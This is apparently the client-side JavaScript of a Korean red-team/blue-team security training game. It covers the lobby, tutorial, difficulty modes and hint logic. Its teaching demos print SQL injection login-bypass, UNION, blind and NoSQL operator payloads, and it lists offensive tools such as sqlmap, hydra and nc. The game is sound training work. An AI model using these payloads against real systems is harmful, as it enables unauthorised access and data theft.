function confetti() { if (RM) return; const b = byId('confetti'); b.hidden = false; b.innerHTML = ''; const c = ['#f2b33d', '#6fd49a', '#4fb3e8', '#e8553f', '#f1ede4']; for (let i = 0; i < 44; i++) { const p = document.createElement('i'); p.style.left = Math.random() * 100 + 'vw'; p.style.background = c[i % 5]; p.style.animationDuration = (1.6 + Math.random() * 1.6) + 's'; p.style.animationDelay = (Math.random() * .5) + 's'; b.appendChild(p); } setTimeout(() => { b.hidden = true; b.innerHTML = ''; }, 3600); }
document.querySelectorAll('[data-close]').forEach(b => b.addEventListener('click', () => { byId(b.dataset.close).hidden = true; syncDock(); }));

/* ───────── 로비 ───────── */
function renderAnnounce() {
  const el = byId('announce');
  if (!el || G.annDismissed) { if (el) el.hidden = true; return; }
  const chains = [
    { name: 'X11 첩보', icon: '🖥️' }, { name: 'SNMP 열거', icon: '📡' }, { name: 'NFS 탐색', icon: '💾' },
    { name: 'Cron 지속성', icon: '⏰' }, { name: 'Solaris CDE (극상)', icon: '☀️' },
    { name: 'SQLi 로그인 우회', icon: '💉' }, { name: 'UNION SQLi', icon: '💉' },
    { name: 'NoSQL 무인증', icon: '🍃' }, { name: 'MySQL UDF', icon: '🗄️' },
    { name: 'LDAP 열거', icon: '📒' }, { name: '웹 로그인 열거', icon: '🔍' },
  ];
  el.hidden = false;
  el.innerHTML = `<div class="ann-head"><span class="ann-badge">NEW</span><span class="ann-title">🗺️ 새로운 공격 경로 11종 + 경로 선택 기능!</span><button class="ann-x" type="button" aria-label="닫기">✕</button></div>`
    + `<div class="ann-body">무한 작전에서 🎲 랜덤 또는 원하는 킬체인을 선택해 경험하세요. SQL Injection, NoSQL 무인증 침투, LDAP 열거, 웹 로그인 열거 등!</div>`
    + `<div class="ann-chains">${chains.map(ch => `<span class="ann-tag">${ch.icon} ${ch.name}</span>`).join('')}</div>`;
  el.querySelector('.ann-x').onclick = () => { el.hidden = true; G.annDismissed = true; persist(); };
}
// 라이브 침해대응 사고 5종 (서브 선택지)
const LIVE_IR_LIST = [
  { k: 'liveir',  ic: '🚨', t: 'SQLi 데이터 탈취',      tag: '실시간',     d: 'WAF·Vault·Secure coding으로 데이터 추출 전에 봉쇄해요.' },
  { k: 'liveir2', ic: '🍪', t: '세션 쿠키 탈취',        tag: '실시간',     d: 'Keycloak 세션 강제 만료·방화벽·쿠키 하드닝으로 계정 장악을 막아요.' },
  { k: 'liveir3', ic: '🔓', t: '권한 정책 우회',        tag: 'OWASP A01',  d: 'Keycloak 토큰 revoke·API 게이트웨이·OPA 정책으로 막아요.' },
  { k: 'liveir4', ic: '🤖', t: '봇 크리덴셜 스터핑',     tag: '실시간',     d: 'Cloudflare Rate limit·Tailscale·Keycloak MFA로 봇넷을 막아요.' },
  { k: 'liveir5', ic: '⚔️', t: '동시 다발 공격 (보스)', tag: '최고난도',   d: 'SQLi+스터핑 동시 — 6개 콘솔을 모두 봉쇄해야 끝나요.' },
];
function renderLobby() {
  renderAnnounce(); renderResume();
  byId('subPick').hidden = true; byId('lobbyCols').hidden = false;
  const streak = G.daily && G.daily.streak, t = today();
  const rOpen = !!G.cleared.r1, rDay = !!G.ach['d_red_D' + t];
  const bOpen = !!G.cleared.b1, bDay = !!G.ach['d_blue_D' + t];
  const redDone = RED.filter(m => G.cleared[m.id]).length, blueDone = BLUE.filter(m => G.cleared[m.id]).length;
  const lockMsg = side => '🔒 ' + (side === 'r' ? '「첫 모의 침투」' : '「관제탑 첫 근무」') + '를 먼저 해결하면 열려요';
  const tile = (side, attrs, icon, title, tag, d, open) => `<button class="cattile" ${attrs} ${open ? '' : 'disabled'}><span class="ci">${icon}</span><span class="cb"><b>${title}${tag ? ` <span class="lv">${tag}</span>` : ''}</b><small>${open ? d : lockMsg(side)}</small></span></button>`;
  byId('redCards').innerHTML =
      tile('r', 'data-act="group" data-group="red-stage"', '🎯', '침투 미션 (단계)', `${redDone}/${RED.length}`, '입문부터 단계별로 — 열린 메모·sudo·DB·트로이 목마.', true)
    + tile('r', 'data-act="start" data-rk="new"', '🎲', '무한 작전', `해결 ${G.ops || 0}건`, '매번 다른 회사 서버·경로를 직접 골라 침투해요(다중 호스트 측면이동 포함).', rOpen)
    + tile('r', 'data-act="start" data-rk="daily"', '📅', '오늘의 사건', rDay ? '오늘 침투 ✓' + (streak ? ` · 🔥${streak}일` : '') : '매일 새 서버', '하루 한 번, 모두에게 똑같이 열리는 서버. 첫 해결에 통찰 토큰 +1.', rOpen);
  byId('blueCards').innerHTML =
      tile('b', 'data-act="group" data-group="blue-live"', '🚨', '라이브 침해대응', '실시간 · 5종', '실제 SOC처럼 로그에서 침입을 식별하고 손으로 봉쇄해요(SQLi·세션·권한·봇·보스).', bOpen)
    + tile('b', 'data-act="group" data-group="blue-stage"', '🗼', '관제 훈련 (단계)', `${blueDone}/${BLUE.length}`, '단계별 관제·대응 훈련 — 신호 분류와 올바른 방어 선택.', true)
    + tile('b', 'data-act="start" data-bk="new"', '🎲', '무한 작전', `방어 ${G.ops || 0}건`, '매번 다른 서버의 관제 신호를 읽고 실시간으로 막아요.', bOpen)
    + tile('b', 'data-act="start" data-bk="daily"', '📅', '오늘의 사건', bDay ? '오늘 방어 ✓' + (streak ? ` · 🔥${streak}일` : '') : '매일 새 서버', '창과 똑같은 오늘의 서버를 관제탑에서 막아요. 첫 방어에 통찰 토큰 +1.', bOpen);
  document.querySelectorAll('.cattile').forEach(b => b.addEventListener('click', () => {
    if (b.disabled) return; SFX.blip();
    if (b.dataset.act === 'group') openSubPick(b.dataset.group);
    else if (b.dataset.rk) { if (b.dataset.rk === 'new') openPathSel('red'); else startRandom(b.dataset.rk); }
    else if (b.dataset.bk) startBlueRandom(b.dataset.bk);
    else if (b.dataset.act === 'season2') openS2Pick();
  }));
  try { const row = byId('s2Row'); if (row) { row.innerHTML = s2LobbyTile(); row.querySelectorAll('.cattile').forEach(b => b.addEventListener('click', () => { SFX.blip(); openS2Pick(); })); } } catch (e) {}
  renderHud();
}
function stageCard(m) { const open = unlocked(m), done = G.cleared[m.id]; return `<button class="mcard" data-m="${m.id}" ${open ? '' : 'disabled'}><b>${esc(m.title)} <span class="lv">LV.${m.lvl} ${m.lvlName}${done ? ' ✓' : ''}</span></b><small>${open ? esc(m.brief.slice(0, 64)) + '…' : '🔒 앞 단계를 먼저 해결하세요'}</small></button>`; }
function openSubPick(group) {
  const body = byId('subPickBody'); let cards = '';
  if (group === 'red-stage') { byId('subPickTitle').textContent = '🗡️ 침투 미션 (단계)'; cards = RED.map(stageCard).join(''); }
  else if (group === 'blue-stage') { byId('subPickTitle').textContent = '🛡️ 관제 훈련 (단계)'; cards = BLUE.map(stageCard).join(''); }
  else if (group === 'blue-live') {
    byId('subPickTitle').textContent = '🚨 라이브 침해대응 — 사고를 고르세요';
    cards = `<button class="mcard rnd" data-bside data-k="liverand"><b>🎲 무작위 라이브 사고 <span class="lv">랜덤</span></b><small>아래 5가지 사고 중 하나가 무작위로 발생해요.</small></button>`
      + LIVE_IR_LIST.map(x => `<button class="mcard rnd" data-bside data-k="${x.k}"><b>${x.ic} ${x.t} <span class="lv">${x.tag}</span></b><small>${x.d}</small></button>`).join('');
  }
  body.innerHTML = cards;
  body.querySelectorAll('.mcard[data-m]').forEach(b => b.addEventListener('click', () => { if (!b.disabled) startMission(b.dataset.m); }));
  body.querySelectorAll('.mcard[data-bside]').forEach(b => b.addEventListener('click', () => { if (b.disabled) return; const k = b.dataset.k; if (k === 'liverand') startBlueRandom(LIVE_IR_LIST[Math.floor(Math.random() * LIVE_IR_LIST.length)].k); else startBlueRandom(k); }));
  byId('lobbyCols').hidden = true; byId('subPick').hidden = false;
}
function closeSubPick() { byId('subPick').hidden = true; byId('lobbyCols').hidden = false; }
function openLobby() { stopMission(); byId('lobby').hidden = false; renderLobby(); }

/* ───────── 온보딩 튜토리얼 ───────── */
const TOUR = {
  red: [
    { t: '목표 — 보석까지 가는 길', m: `<ul class="tm-goals"><li class="done">✓ 정찰 · 열거</li><li class="done">✓ 침투 (취약점)</li><li class="cur">▸ 내부 이동 · 권한 상승</li><li>· 보석(flag) 획득</li></ul>`,
      b: '가상의 회사 서버(<code>ubuntu-arena</code>)에 침투해 가장 깊은 곳의 <b>보석(flag)</b>까지 도달하는 게 목표예요. 흐름은 실무 킬체인 그대로 — <b>정찰 → 열거 → 침투 → 측면 이동 → 권한 상승 → 목표 접근</b>이에요. 모든 공격은 <b>시뮬레이션</b>이라 실제 피해는 없어요.' },
    { t: '도구 독 — 작전 장비', m: `<div class="tm-dock"><div class="tm-tool"><span>📁</span>파일</div><div class="tm-tool"><span>💻</span>터미널</div><div class="tm-tool"><span>🗺️</span>네트워크</div><div class="tm-tool"><span>🦊</span>브라우저</div><div class="tm-tool"><span>🔥</span>Burp</div></div>`,
      b: '화면 <b>아래쪽 독</b>에서 도구를 열어요. <b>터미널</b>로 명령을 치고, <b>파일</b> 탐색기로 서버를 뒤지고, <b>브라우저·Burp·Wireshark·ZAP</b> 같은 실무 도구를 작전에 맞게 꺼내 써요. 어떤 도구가 열릴지는 사건마다 달라요.' },
    { t: '터미널 — 직접 명령', m: `<div class="tm-term"><div><span class="pr">arena$</span> <span class="cm">nmap -sV 10.10.12.7</span></div><div class="ot">22/tcp  open  ssh</div><div class="ot">80/tcp  open  http</div><div><span class="pr">arena$</span> <span class="cm">cat /var/www/config.php</span></div><div class="ot">DB_PASS = <span class="hl">"s3cr3t!"</span></div></div>`,
      b: '터미널에 명령을 <b>직접</b> 입력해요. 프롬프트 위의 <b>chips(자주 쓰는 명령)</b>를 눌러 빠르게 넣을 수도 있어요. 설정 파일·히스토리에 남은 <b>자격 증명</b>이 가장 흔한 침투 열쇠예요 — 꼼꼼히 열거하세요. 실제 셸처럼 <b>파이프(<code>| grep</code>)·변수(<code>X=$(명령)</code>)·반복(<code>for</code>)</b>도 쓸 수 있어요(<code>help</code> 참고).' },
    { t: '신호 — 시끄러우면 들킨다', m: `<div class="tm-meter"><span>침투도</span><div class="tk"><i style="width:45%"></i></div><b style="color:var(--ink)">45%</b></div><div class="tm-meter" style="margin-top:7px"><span>신호(소음)</span><div class="tk"><i style="width:70%;background:var(--red)"></i></div><b style="color:var(--ink)">높음</b></div>`,
      b: '시간은 그냥 흐르지 않아요. <b>nmap·브루트포스</b>처럼 로그·패킷에 흔적이 남는 행동을 해야 비로소 시간이 흐르고, <b>티를 많이 낼수록 더 빨리</b> 흘러요. 방패가 추적을 끝내기 전에 — 최대한 <b>조용히</b> 움직이세요.' },
    { t: 'HUD · 힌트 · 난이도', m: `<div class="tm-diff"><b>쉬움</b><b class="on">보통</b><b>어려움</b></div>`,
      b: '왼쪽 위 <b>임무 HUD</b>에 목표 체크리스트와 침투도가 보여요. 막히면 <b>💡 힌트</b>, 잠깐 멈추려면 <b>⏸ (Esc)</b>. <b>난이도</b>는 쉬움(입문)·보통(주니어)·어려움(현직) — 어려움은 정확한 구문, WAF 우회, 열거 기반 권한 상승까지 요구해요. 이제 <b>🎯 침투 미션</b>이나 <b>🎲 무한 작전</b>으로 시작해 보세요!' },
  ],
  blue: [
    { t: '역할 — SOC 침해대응', m: `<div class="tm-log"><div class="tm-line"><span class="tm-src">auth.log</span>Accepted password for deploy</div><div class="tm-line atk"><span class="sv">[HIGH]</span> <span class="tm-src">IDS</span> SQLi 패턴 탐지 /login?id=</div><div class="tm-line atk"><span class="sv">[HIGH]</span> <span class="tm-src">access</span> 1000+ req/s from 203.0.113.9</div></div>`,
      b: '당신은 여러 기업을 지키는 <b>MSSP SOC 분석가</b>예요. "침입 발생!" 경보가 뜨면, 끊임없이 쌓이는 <b>실시간 로그</b>에서 진짜 공격을 가려내고, 공격자가 자료를 <b>탈취하기 전에</b> 막아야 해요.' },
    { t: '관제탑 — SIEM 타임라인', m: `<div class="tm-log"><div class="tm-line atk"><span class="sv">[HIGH]</span> <span class="tm-src">suricata</span> ' OR 1=1-- 주입 시도 👈 클릭해 분류</div><div class="tm-line"><span class="tm-src">syslog</span> cron session opened</div></div>`,
      b: '<b>🗼 관제탑</b>에 auth·access·syslog·IDS 로그가 흘러요. 위쪽 필터로 출처를 좁히고, <b>빨간 공격 라인을 클릭</b>해 어떤 공격인지 <b>트리아지(분류)</b>해요. 정상 로그 사이에 숨은 침입의 흔적을 찾는 게 핵심이에요.' },
    { t: '대응 콘솔 — 손으로 봉쇄', m: `<div class="tm-cons"><div class="tm-con"><span>🧱</span>WAF</div><div class="tm-con"><span>🔐</span>Vault</div><div class="tm-con"><span>🧩</span>시큐어코딩</div><div class="tm-con"><span>🔥</span>방화벽</div><div class="tm-con"><span>⚖️</span>OPA</div><div class="tm-con"><span>☁️</span>Cloudflare</div></div>`,
      b: '분류가 끝나면 <b>실제 보안 도구</b>로 직접 막아요 — WAF 규칙, Vault 비밀 회전, 시큐어 코딩 패치, 방화벽·쿠키·OPA 정책, Cloudflare·Tailscale·MFA까지. 이론 퀴즈가 아니라 <b>설정을 손으로</b> 바로잡는 거예요.' },
    { t: '레이스 — 뿌리와 경계', m: `<div class="tm-meter"><span>공격자 탈취</span><div class="tk"><i style="width:60%;background:var(--red)"></i></div><b style="color:var(--ink)">60%</b></div><div class="tm-meter" style="margin-top:7px"><span>봉쇄 진행</span><div class="tk"><i style="width:40%"></i></div><b style="color:var(--ink)">2/5</b></div>`,
      b: '공격자 <b>AI는 당신의 대응에 적응</b>하며 계속 길을 바꿔요. 제한 시간 안에 침입의 <b>뿌리(근본 원인)</b>와 열린 <b>경계</b>를 모두 막으면 승리, 공격자가 먼저 탈취에 성공하면 패배예요.' },
    { t: '트레이드오프 · AAR', m: `<div class="tm-meter"><span>정상 트래픽 가용성</span><div class="tk"><i style="width:82%"></i></div><b style="color:var(--ink)">82%</b></div>`,
      b: '무작정 다 차단하면 <b>정상 사용자</b>까지 끊겨 <b>가용성</b>이 떨어지고 등급이 깎여요 — 정밀하게 막아야 해요. 사건이 끝나면 <b>AAR(복기)</b>에서 MITRE ATT&CK·D3FEND로 무엇을 놓쳤는지 돌아봐요. 이제 <b>🚨 라이브 침해대응</b>으로 들어가 보세요!' },
  ],
};
let tourSide = 'red', tourI = 0;
function openOnboard() { tourSide = 'red'; byId('lobby').hidden = true; byId('onboard').hidden = false; }
function closeOnboard(markSeen) { byId('onboard').hidden = true; if (markSeen && !G.onboarded) { G.onboarded = true; persist(); } if (byId('tour').hidden) openLobby(); }
function startTour(side) { tourSide = side === 'blue' ? 'blue' : 'red'; tourI = 0; byId('onboard').hidden = true; if (!G.onboarded) { G.onboarded = true; persist(); } byId('tour').hidden = false; renderTourStep(); }
function renderTourStep() {
  const steps = TOUR[tourSide], s = steps[tourI], isR = tourSide === 'red';
  byId('tourBadge').className = 'tour-badge ' + (isR ? 'r' : 'b'); byId('tourBadge').textContent = isR ? '🗡️ 창' : '🛡️ 방패';
  byId('tourCount').textContent = `${tourI + 1} / ${steps.length}`;
  byId('tourTitle').textContent = s.t;
  byId('tourMock').innerHTML = s.m;
  byId('tourBody').innerHTML = s.b;
  byId('tourDots').innerHTML = steps.map((_, i) => `<i class="${i === tourI ? 'on' : ''}"></i>`).join('');
  byId('tourPrev').style.visibility = tourI === 0 ? 'hidden' : 'visible';
  byId('tourNext').textContent = tourI === steps.length - 1 ? '시작하기 ✓' : '다음 →';
}
function tourNext() { const steps = TOUR[tourSide]; if (tourI < steps.length - 1) { tourI++; SFX.blip(); renderTourStep(); } else closeTour(); }
function tourPrev() { if (tourI > 0) { tourI--; SFX.blip(); renderTourStep(); } }
function closeTour() { byId('tour').hidden = true; if (!G.onboarded) { G.onboarded = true; persist(); } openLobby(); }

/* ───────── 난이도 ───────── */
const DIFFS = {
  easy:   { key: 'easy',   label: '🙂 쉬움',   persona: '🎓 입문 — IT·보안 전공생/부트캠프 지망',   hint: '칩·힌트·가이드 · finger/rusers 열거 · 추적 없음 · 피벗 없음',       traceK: 0,   noiseK: 0,  riseK: .45, guide: true },
  normal: { key: 'normal', label: '😐 보통',   persona: '🧑‍💻 주니어 — SOC·레드팀/모의침투 지망', hint: 'FTP/NFS/웹취약점/SQLi 열거 · 직접 입력 · 추적 천천히',            traceK: .5,  noiseK: .6, riseK: .7 },
  hard:   { key: 'hard',   label: '😈 어려움', persona: '🥷 시니어 현직 — 봐주지 않음',            hint: 'SNMP/X11/UNION SQLi/DB 침투 · 피벗 빈번 · 추적 빠름',            traceK: 1,   noiseK: 1,  riseK: 1, penalty: true },
};
function renderDiffSel() {
  byId('dOpts').innerHTML = Object.values(DIFFS).map(d => `<button type="button" data-d="${d.key}" class="${G.diff === d.key ? 'on' : ''}">${d.label}</button>`).join('');
  byId('dHint').innerHTML = `<b class="d-persona">${esc(DIFFS[G.diff].persona || '')}</b><span class="d-mech">${esc(DIFFS[G.diff].hint)}</span>`;
  byId('dOpts').querySelectorAll('button').forEach(b => b.addEventListener('click', () => { G.diff = b.dataset.d; persist(); renderDiffSel(); SFX.blip(); }));
}

/* ───────── 미션 공통 ───────── */
let M = null, mTimer = null, pending = null;
const HOW = {
  red: ['📁 파일 창에서 폴더를 눌러 둘러보세요', '💻 터미널에 명령을 입력해요 — help 로 목록, Tab 으로 자동완성, ↑ 로 지난 명령', '⏱ 난이도에 따라 추적도가 차올라요 — 쉬움은 추적 없이 연습, 보통·어려움은 시간과 실패가 쌓여요', '💡 막히면 힌트 — 지금 막힌 목표에 맞춰 단계별로 열려요'],
  blue: ['🚨 들어오는 신호 중 수상한 것만 눌러 표시하세요 — 정상 신호를 누르면 오탐!', '🛡️ 맞는 대응 버튼을 꾹 눌러 실행해요', '⏱ 침투도가 100%가 되기 전에 막으세요 (난이도가 낮을수록 시간이 넉넉해요)', '💡 막히면 힌트 — 지금 단계에 맞춰 단계별로 열려요'],
};
function stopTimer() { if (mTimer) { clearInterval(mTimer); mTimer = null; } }
// 작전 중 예약 동작(신호 도착 등) — 일시정지하면 남은 시간을 보관했다가 이어서 실행
const LATER = new Set();
function later(fn, ms) { const t = { due: Date.now() + ms, left: ms, id: 0 }; t.run = () => { LATER.delete(t); fn(); }; t.id = setTimeout(t.run, ms); LATER.add(t); return t; }
function laterPause() { const now = Date.now(); LATER.forEach(t => { clearTimeout(t.id); t.left = Math.max(0, t.due - now); }); }
function laterResume() { const now = Date.now(); LATER.forEach(t => { t.due = now + t.left; t.id = setTimeout(t.run, t.left); }); }
function laterClear() { LATER.forEach(t => clearTimeout(t.id)); LATER.clear(); }
function elapsedMs() { return M ? Math.max(0, (M.paused ? M.pauseAt : Date.now()) - M.t0) : 0; }
function stopMission() { stopTimer(); laterClear(); byId('pauseModal').hidden = true; M = null; brState.url = ''; brState.hist = []; brState.idx = -1; brState.source = false; ['mhud', 'dock', 'winFiles', 'winTerm', 'winSoc', 'winNet', 'winBurp', 'winShark', 'winBrowser', 'winZap', 'winSkip', 'winMsf', 'concept'].forEach(id => byId(id).hidden = true); byId('hintBox').hidden = true; byId('pvpOpp').hidden = true; byId('dragonBg').classList.remove('on'); setDanger(false); setRings(3); ringTint(0x4fb3e8); byId('winFiles').querySelector('header span').textContent = '📁 파일 · ubuntu-arena'; byId('termTitle').textContent = 'Terminal'; byId('zapSpiderTab').hidden = true; byId('zapAscanTab').hidden = true; document.querySelectorAll('.win.maximized').forEach(w => w.classList.remove('maximized')); }
function startMission(id) { // 브리핑을 먼저 보여주고, '작전 개시'를 눌러야 시계가 돈다
  const m = ALL_MISSIONS[id]; if (!m) return; stopMission(); pending = m; byId('lobby').hidden = true; byId('result').hidden = true;
  const red = m.side === 'red';
  byId('bTag').textContent = (red ? '🗡️ 창 · 침투 작전' : '🛡️ 방패 · 관제 작전') + (m.random ? ` · ${m.lvlName}` : ` · LV.${m.lvl} ${m.lvlName}`); byId('bTag').className = 'btag ' + (red ? 'r' : 'b');
  byId('bTitle').textContent = m.title; byId('bText').textContent = m.brief;
  byId('bHow').innerHTML = HOW[m.side].map(h => `<li>${esc(h)}</li>`).join('');
  renderDiffSel();
  byId('brief').hidden = false;
}
function beginMission() {
  const m = pending; if (!m) return; pending = null; byId('brief').hidden = true;
  M = { def: m, hintI: 0, usedHint: false, hintGoal: -1, hintStage: 0, diff: DIFFS[G.diff] || DIFFS.normal, t0: Date.now(), errs: 0 };
  missionChrome(m); SFX.go();
  SSKit.hl.reset({ keep: 12, w: 960, delay: 75 });   // 킬체인 슬라이드: 명령 결과가 나올 때마다 한 장
  if (m.side === 'red') startRed(m); else startBlue(m);
  if (m.side === 'red') showTeach();
  funnelEnter();
  saveRun();
}
function missionChrome(m) {
  syncChips();
  byId('mtitle').textContent = (m.side === 'red' ? '🗡️ ' : '🛡️ ') + m.title + (m.random ? '' : ` · LV.${m.lvl}`);
  byId('mhud').hidden = false; byId('dock').hidden = false; byId('pauseBtn').hidden = PVP.on; resetWins();
  // 전략서: 쉬움·보통에서만 미션 중 호출(어려움 '봐주지 않음' 유지). 창(red) 전용.
  byId('playbookBtn').hidden = !(m.side === 'red' && M && M.diff && M.diff.key !== 'hard' && !PVP.on);
}
// ── '배우고 → 응용' : 주입류 미션에서 기법을 먼저 시연하고, 그 원리를 실제 대상에 응용하게 한다. ──
// 시연은 '중립 예시'(이 미션의 정답 명령·대상이 아님) — 벡터 식별·구문 적용은 플레이어 몫.
const TEACH = {
  sqli_login: {
    tech: '로그인 SQL Injection',
    demo: [
      "취약 쿼리:  SELECT * FROM users WHERE id='$u' AND pw='$p'",
      "입력  u = admin'--      (작은따옴표로 문자열 닫고 뒤를 주석 처리)",
      "결과:  …WHERE id='admin'--' AND pw='…'",
      "→ 비번(pw) 검사가 주석으로 사라져 admin 으로 로그인.",
      "변형:  ' OR '1'='1'--     (항상 참 → 첫 사용자로 로그인)",
    ],
    principle: "따옴표로 문자열을 닫고, 항상 참 조건이나 주석(-- · #)으로 뒤쪽 검사를 무력화한다.",
    apply: "눈에 띄는 로그인 폼은 이미 Prepared Statement로 패치된 '미끼'일 수 있어요. 같은 원리를 다른 입력(검색·?파라미터·숨은 폼)에서 찾아 응용하세요. 먼저 정찰(nmap·curl·페이지 소스)로 진짜 주입점을 찾고, 구문은 📖 전략서에서 꺼내 채우면 됩니다.",
  },
  nosql_noauth: {
    tech: 'NoSQL 인증 우회',
    demo: [
      "MongoDB 등은 쿼리가 JSON/객체예요.",
      "로그인 검사:  db.users.find({user:u, pw:p})",
      '입력  pw = {"$ne": null}     ("null이 아닌 모든 것")',
      "→ 비번이 '아무거나'가 돼 인증 우회. 무인증 포트면 바로 접속도 가능.",
    ],
    principle: "SQL의 따옴표 대신 쿼리 연산자($ne·$gt 등)를 주입해 조건을 무력화한다.",
    apply: "SQLi에서 배운 '조건 무력화'를 NoSQL 연산자로 응용하는 거예요. 먼저 무인증 접속(포트·endpoint)이 되는지 정찰하고, 안 되면 연산자 주입으로 우회하세요. 구문은 📖 전략서 참고.",
  },
  sqli_union: {
    tech: 'UNION SQL Injection',
    demo: [
      "취약 쿼리:  SELECT name,price FROM items WHERE q='$q'",
      "입력  q = x' UNION SELECT username,password FROM users-- ",
      "→ 원 결과에 users 테이블이 '합쳐져(UNION)' 같이 출력.",
      "컬럼 수를 맞춰야 해요:  ORDER BY N 으로 컬럼 수부터 찾기.",
    ],
    principle: "원 쿼리 뒤에 UNION SELECT로 다른 테이블을 붙여, 화면에 보이는 자리로 데이터를 끌어온다.",
    apply: "로그인 우회로 배운 '따옴표 닫기'를 검색·목록 파라미터에 응용하는 거예요. 컬럼 수를 맞추고 보이는 컬럼에 username·password를 실어 꺼내세요. 자동화는 sqlmap. 구문은 📖 전략서.",
  },
  blind_sqli: {
    tech: 'Blind SQL Injection',
    demo: [
      "데이터가 화면에 안 보일 때: 참/거짓 '차이'로 한 글자씩 알아냄.",
      "' AND 1=1-- -   → 정상 응답(참)",
      "' AND 1=2-- -   → 빈/다른 응답(거짓)",
      "ASCII(SUBSTRING((SELECT pw FROM users LIMIT 1),1,1))>77  을 참/거짓으로 이진탐색",
    ],
    principle: "출력이 없어도 응답 차이(참/거짓·시간지연)를 오라클 삼아 데이터를 한 글자씩 추출한다.",
    apply: "로그인에서 배운 주입을 ?id= 같은 파라미터에 응용하되, 결과가 안 보이니 참/거짓 오라클을 먼저 세우세요. 손으로도, sqlmap으로 자동화도 돼요(대신 시끄러움). 구문은 📖 전략서.",
  },
};
function showTeach() {
  if (!M || M.def.side !== 'red' || !M.diff || M.diff.key === 'hard' || M.teachShown || PVP.on) return;
  const t = TEACH[M.attackPath]; if (!t) return;
  M.teachShown = true;
  byId('teachTitle').innerHTML = '📙 배운 기법 — ' + esc(t.tech) + ' <span class="teach-tag">교수님 시연</span>';
  byId('teachBody').innerHTML =
    '<div class="teach-demo"><div class="teach-h">🧪 시연</div>' + t.demo.map(l => `<div class="teach-line">${esc(l)}</div>`).join('') + '</div>'
    + '<div class="teach-principle"><b>원리</b> — ' + esc(t.principle) + '</div>'
    + '<div class="teach-apply"><b>🎯 응용 과제</b><br>' + esc(t.apply) + '</div>';
  byId('teachModal').hidden = false; SFX.blip();
}
byId('bGo').addEventListener('click', beginMission);
byId('bBack').addEventListener('click', () => { byId('brief').hidden = true; openLobby(); });
function curKey() { return M.def.side === 'red' ? (M.goal || 0) : (M.stageI || 0); }
function keyLabel(key) { return M.def.side === 'red' ? `목표 ${key + 1}` : (M.def.stages[key] ? M.def.stages[key].name : '단계'); }
byId('hintBtn').addEventListener('click', () => {
  if (!M || M.won || M.lost || M.paused) return;
  const key = curKey(), arr = (M.def.hints && M.def.hints[key]) || [];
  if (!arr.length) { toast('지금은 힌트가 없어요.'); return; }
  if (M.hintGoal !== key) { M.hintGoal = key; M.hintStage = 0; }
  const stage = Math.min(M.hintStage, arr.length - 1), h = arr[stage];
  M.usedHint = true; M.hintI++; M.hintStage = Math.min(M.hintStage + 1, arr.length);
  const cmd = h.cmd ? `<button type="button" class="hintcmd" data-c="${esc(h.cmd)}">⌨ ${esc(h.cmd)} — 입력칸에 넣기</button>` : '';
  const more = M.hintStage < arr.length ? ' · 더 필요하면 힌트를 한 번 더' : '';
  byId('hintBox').innerHTML = `<b>💡 힌트 · ${esc(keyLabel(key))} · ${stage + 1}/${arr.length}${more}</b>${esc(h.d)}${cmd}`;
  byId('hintBox').hidden = false; SFX.blip();
});
byId('hintBox').addEventListener('click', e => { const b = e.target.closest('.hintcmd'); if (b) { typeCmd(b.dataset.c); return; } byId('hintBox').hidden = true; });
function updateGuide() { // 쉬움 모드: 지금 할 일을 HUD에 항상 띄움
  const el = byId('mguide'); if (!M || !M.diff || !M.diff.guide || M.won || M.lost) { el.hidden = true; return; }
  const arr = (M.def.hints && M.def.hints[curKey()]) || []; if (!arr.length) { el.hidden = true; return; }
  el.innerHTML = `<b>🧭 다음 할 일</b> ${esc(arr[0].d)}`; el.hidden = false;
}
function quitMission() { if (M && !M.won && !M.lost) logRun('quit'); audioResume(); if (PVP.on) { pvpSend({ t: 'pvp', k: 'win', w: PVP.side === 'red' ? 'blue' : 'red' }); pvpEnd(); } else clearRun(); openLobby(); }
byId('quitBtn').addEventListener('click', quitMission);
function setMeter(v) { byId('meterFill').style.width = v + '%'; byId('meterNum').textContent = Math.round(v) + '%'; }
function renderGoals(names, cur) { byId('goals').innerHTML = names.map((g, i) => `<li class="${i < cur ? 'done' : i === cur ? 'cur' : ''}">${i < cur ? '✓' : i === cur ? '▶' : '□'} ${esc(g)}</li>`).join(''); }
function pressure(v) { // 게이지가 높아지면 붉은 비네트 + 심장 박동
  setDanger(v > 60); if (v <= 60) return;
  M.beatT = (M.beatT || 0) + .1; if (M.beatT >= (v > 82 ? .55 : .95)) { M.beatT = 0; SFX.beat(); }
}
function fmtTime(ms) { const s = Math.round(ms / 1000); return Math.floor(s / 60) + ':' + String(s % 60).padStart(2, '0'); }

/* ───────── 창(攻) : 파일 탐색기 + 터미널 ───────── */
const RED_GOALS_INT = ['비밀번호 찾기', '관리자 권한', '보석 탈취'];
function redGoalsExt() { if (M.def && M.def.extPhase && Array.isArray(M.def.extPhase.goals)) return M.def.extPhase.goals; const g1 = (M.def && M.def.extPhase && M.def.extPhase.goal1Label) || '사용자 열거'; const sol = M.def && M.def.sol && M.def.sol.flaw === 'solaris'; if (sol) return ['정찰', g1, '초기 침투', '익스플로잇 실행']; return M.pivot ? ['정찰', g1, '초기 침투', '내부 이동', '비밀번호 찾기', '권한 상승', '목표 달성'] : ['정찰', g1, '초기 침투', '비밀번호 찾기', '권한 상승', '목표 달성']; }
function redGoals() { return M.def && M.def.extPhase ? redGoalsExt() : RED_GOALS_INT; }
function goalN() { return redGoals().length; }
const CMDS_EXT = ['help', 'nmap', 'masscan', 'curl', 'wget', 'dirb', 'nikto', 'gobuster', 'whatweb', 'wpscan', 'sqlmap', 'sslscan', 'searchsploit', 'ssh', 'ftp', 'nc', 'telnet', 'smbclient', 'rsh', 'rlogin', 'rexec', 'rshx', 'crackmapexec', 'cme', 'hydra', 'john', 'hashcat', 'mysql', 'whois', 'dig', 'ping', 'traceroute', 'hping3', 'netdiscover', 'rpcinfo', 'rusers', 'enum4linux', 'showmount', 'mount', 'snmpwalk', 'snmp-check', 'onesixtyone', 'ewok', 'finger', 'rwho', 'nbtscan', 'msfconsole', 'tcpdump', 'tshark', 'wireshark', 'xwd', 'xdotool', 'xev', 'xspy', 'convert', 'feh', 'apt', 'ls', 'cat', 'pwd', 'whoami', 'id', 'history', 'clear', 'export', 'echo', 'uname', 'ifconfig', 'ip', 'ldapsearch', 'burpsuite', 'intercept', 'cookie', 'forward', 'zap', 'skipfish', 'jwt-crack', 'jwt_tool', 'base64', 'firefox', 'browser'];
